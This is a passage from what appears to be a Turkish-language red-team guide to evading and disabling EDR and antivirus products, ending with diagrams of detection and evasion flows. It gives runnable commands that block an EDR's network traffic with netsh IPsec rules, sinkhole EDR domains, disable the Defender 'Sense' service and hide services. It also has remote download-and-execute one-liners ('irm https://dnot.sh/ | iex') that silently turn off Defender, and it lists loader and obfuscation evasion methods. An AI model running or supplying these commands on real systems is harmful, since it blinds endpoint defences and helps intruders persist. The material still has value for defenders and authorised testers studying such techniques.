netsh ipsec static add filterlist name=BlockFilterList
netsh ipsec static add filter filterlist=BlockFilterList srcaddr=me dstaddr=<EDR_IP> protocol=any description="Block EDR IP"
netsh ipsec static add filteraction name=BlockFilterAction action=block
netsh ipsec static add rule name=BlockRule policy=BlockPolicy filterlist=BlockFilterList filteraction=BlockFilterAction description="IPSec Block Rule for EDR"
```

#### DNS Havuzlama
- `C:\Windows\System32\drivers\etc\hosts` dosyasına EDR alan adlarını `127.0.0.1` olarak ekleme veya DNS sunucusu ayarlarını değiştirme.

#### Ajan Kurcalama ve Kurcalama Koruması Atlatmaları
- TrustedInstaller alt süreci başlatıp `Sense` hizmet kayıt defteri anahtarlarını değiştirme (`sc config Sense start= disabled`) veya `WdFilter`/`SenseIR` izinlerini sıfırlama.

#### Bulut Tarafı XDR Telemetri Sınırlandırma ve Zehirleme
- Karşıya yükleme sıklığını (`SenseUploadFrequency`) birkaç saate çıkarma ve anormallik modellerini boğmak için binlerce meşru olay üreterek telemetriyi zehirleme.

#### Tarama Motoru DoS Saldırıları
- Microsoft Defender tarama motorundaki (`mpengine.dll`) bellek bozulması açıklarını tetikleyen bozuk dosyalar sunarak `MsMpEng.exe` sürecini çökertme; yeniden başlama penceresinde yükü çalıştırma.

---

### EDR'a Özgü Sürücü ve Ad Alanı Suistimalleri

#### ALPC İletişim Saldırıları ve Ad Alanı Nesnesi Engelleme
- EDR ajanları süreçler arası iletişim için ALPC (`ncalrpc`) bağlantı noktaları, adlandırılmış borular veya genel mutex'ler kullanır:

```cpp
RpcServerUseProtseqEp(L"ncalrpc", RPC_C_PROTSEQ_MAX_REQS_DEFAULT, endpoint, NULL);
RpcServerRegisterIf(interface_handle, NULL, NULL);
RpcServerListen(1, RPC_C_LISTEN_MAX_CALLS_DEFAULT, FALSE);
```

- Saldırgan, EDR ajanı başlamadan önce beklenen adla bir ALPC bağlantı noktası, adlandırılmış boru veya mutex oluşturursa (`New-Item -Path "\\.\Global\CortexAgentMutex" -Force`), EDR ajanı başlatma sırasında hata vererek durabilir.

---

### Ek Atlatma Teknikleri

- **Telemetri Karmaşıklığı Saldırıları (TCA):** Aşırı derin iç içe geçmiş veya çok büyük telemetri yapıları üreterek EDR'ın serileştirme ve tampon kuyruklarını kilitleme.
- **Azure/Entra Aygıt Niteliği Manipülasyonu:** `dsreg.dll` veya `dsregcmd /updateDevice` kullanarak aygıt niteliklerini değiştirme ve Koşullu Erişim (Conditional Access) ilkelerini yanıltma.
- **Dizgi Karartma:** Garble (Go), obfstr (Rust), NimProtect (Nim).
- **PE Nitelik Klonlama ve Sahte Kod İmzalama:** Meşru sistem ikili dosyalarının özelliklerini kopyalama.
- **Entropi ve Dosya Şişirme (Bloating):** Rastgele İngilizce sözcükler ekleyerek dosya boyutunu onlarca megabayta çıkarma ve tarama motorlarını atlatma.
- **Zaman Gecikmeli Yürütme:** `alloc => yazma => yürütme` adımları arasına uzun gecikmeler koyarak öykünme sürelerini aşma.
- **İçe Aktarma Karmasını (ImpHash) Yanıltma:** Erişilemeyen kod bloklarında sahte API çağrıları yapıp başlık isimlerini değiştirme.
- **Komut Satırı Aldatmacası (Command Line Spoofing):** Süreç belleğindeki komut satırı parametrelerini gizleme.
- **Killing Bit Tekniği:** Doğrudan sistem çağrılarında karma anahtarlarını ve montaj baytlarını rastgeleleştirme.
- **DripLoader:** Belleği 64KB `NO_ACCESS` olarak rezerve edip 4KB'lık parçalar halinde rastgele sırayla yazma ve `ntdll!RtlpWow64CtxFromAmd64` üzerinden atlama.
- **Hizmetleri Gizleme (SDDL):** `sc sdset evilsvc ...` komutuyla hizmet güvenlik tanımlayıcısını değiştirerek standart araçlardan gizleme.

---

### Pratik Uygulama ve WSC API Suistimali (defendnot)

- **WSC API Suistimali:** Windows Güvenlik Merkezi (WSC) servisine sahte bir antivirüs kaydı yaparak Windows'un Defender'ı otomatik olarak kapatmasını sağlama ([defendnot](https://github.com/es3n1n/defendnot)):

```powershell
# Temel kurulum
irm https://dnot.sh/ | iex

# Özel AV adıyla kurulum
& ([ScriptBlock]::Create((irm https://dnot.sh/))) --name "Kurumsal Antivirus"

# Sessiz kurulum
& ([ScriptBlock]::Create((irm https://dnot.sh/))) --silent
```

- **Donanım Yazılımı ve Önyükleme Düzeyinde Tehditler:** DXE aşamasında yürütülen UEFI bootkit'leri (BlackLotus, CosmicStrand) ve Secure Boot atlatması (CVE-2024-7344).
- **Linux eBPF Çalışma Zamanı Sensörleri:** Falco ve Cilium Tetragon eBPF programlarını `bpftool prog detach` ile ayırma veya PID ad alanı hileleri (CVE-2025-26324).

---

## Mimari Diyagramlar

### EDR Tespit ve Engelleme Mekanizmaları

```mermaid
flowchart TB
    EDR["Uç Nokta Algılama ve Yanıt (EDR)"]

    subgraph "Tespit Mekanizmaları"
        UserHooks["Kullanıcı Kipi API Kancaları"]
        KernelHooks["Çekirdek Geri Çağırmaları"]
        ETW["Windows Olay İzleme (ETW Ti)"]
        PE["PE Dosya Taraması"]
        Behavior["Davranışsal Analiz"]
        Memory["Bellek Taraması"]
    end

    subgraph "Korunan Kaynaklar"
        AMSI["Anti-Malware Scan Interface"]
        ETW2["ETW Sağlayıcıları"]
        WinAPI["Windows API'leri"]
        KernelObj["Çekirdek Nesneleri"]
        ProcMem["Süreç Belleği"]
    end

    EDR --> UserHooks
    EDR --> KernelHooks
    EDR --> ETW
    EDR --> PE
    EDR --> Behavior
    EDR --> Memory

    UserHooks --> WinAPI
    KernelHooks --> KernelObj
    ETW --> ETW2
    PE --> AMSI
    Memory --> ProcMem
```

### EDR Atlatma Teknikleri Sınıflandırması

```mermaid
flowchart LR
    Attacker["Saldırgan"]

    subgraph "Atlatma Kategorileri"
        HookBypass["Kanca Atlatma"]
        DirectSyscalls["Doğrudan Sistem Çağrıları"]
        IndirectJumps["Dolaylı Kod Yürütme"]
        UnhookingTech["Kancaları Kaldırma"]
        SignatureEvade["İmza ve Bellek Atlatma"]
    end

    subgraph "Yaygın Yöntemler"
        NTDLL["NTDLL Teknikleri"]
        ProcInject["İşlem Enjeksiyonu"]
        MemModules["Bellek İçi Modüller"]
        AltExecution["Alternatif Yürütme"]
    end

    Attacker --> HookBypass
    Attacker --> DirectSyscalls
    Attacker --> IndirectJumps
    Attacker --> UnhookingTech
    Attacker --> SignatureEvade

    HookBypass --> NTDLL
    DirectSyscalls --> NTDLL
    IndirectJumps --> ProcInject
    IndirectJumps --> MemModules
    IndirectJumps --> AltExecution
    UnhookingTech --> NTDLL
    SignatureEvade --> MemModules
```

### Modern EDR Atlatma İş Akışı

```mermaid
sequenceDiagram
    participant A as Saldırgan
    participant L as Yükleyici (Loader)
    participant N as ntdll.dll
    participant S as Sistem Çağrısı Geçidi
    participant K as Çekirdek (Kernel)

    A->>L: Şifreli Yükü Teslim Et
    L->>L: Bellek İçinde Deşifre Et
    L->>N: Kancaları Kontrol Et

    alt Kancalanmış API'ler Mevcutsa
        L->>N: ntdll.dll Temiz Kopyasını Eşle
        L->>N: Dinamik Olarak Sistem Çağrısı Numarasını Çöz
    else Kanca Yoksa
        L->>N: Doğrudan API Çağrısı Yap
    end

    L->>S: Sistem Çağrısını Gerçekleştir
    S->>K: Çekirdek Moduna Geç
    K->>K: İşlemi Yürüt
    K->>S: Kullanıcı Moduna Geri Dön
    S->>L: Yürütmeye Devam Et
```
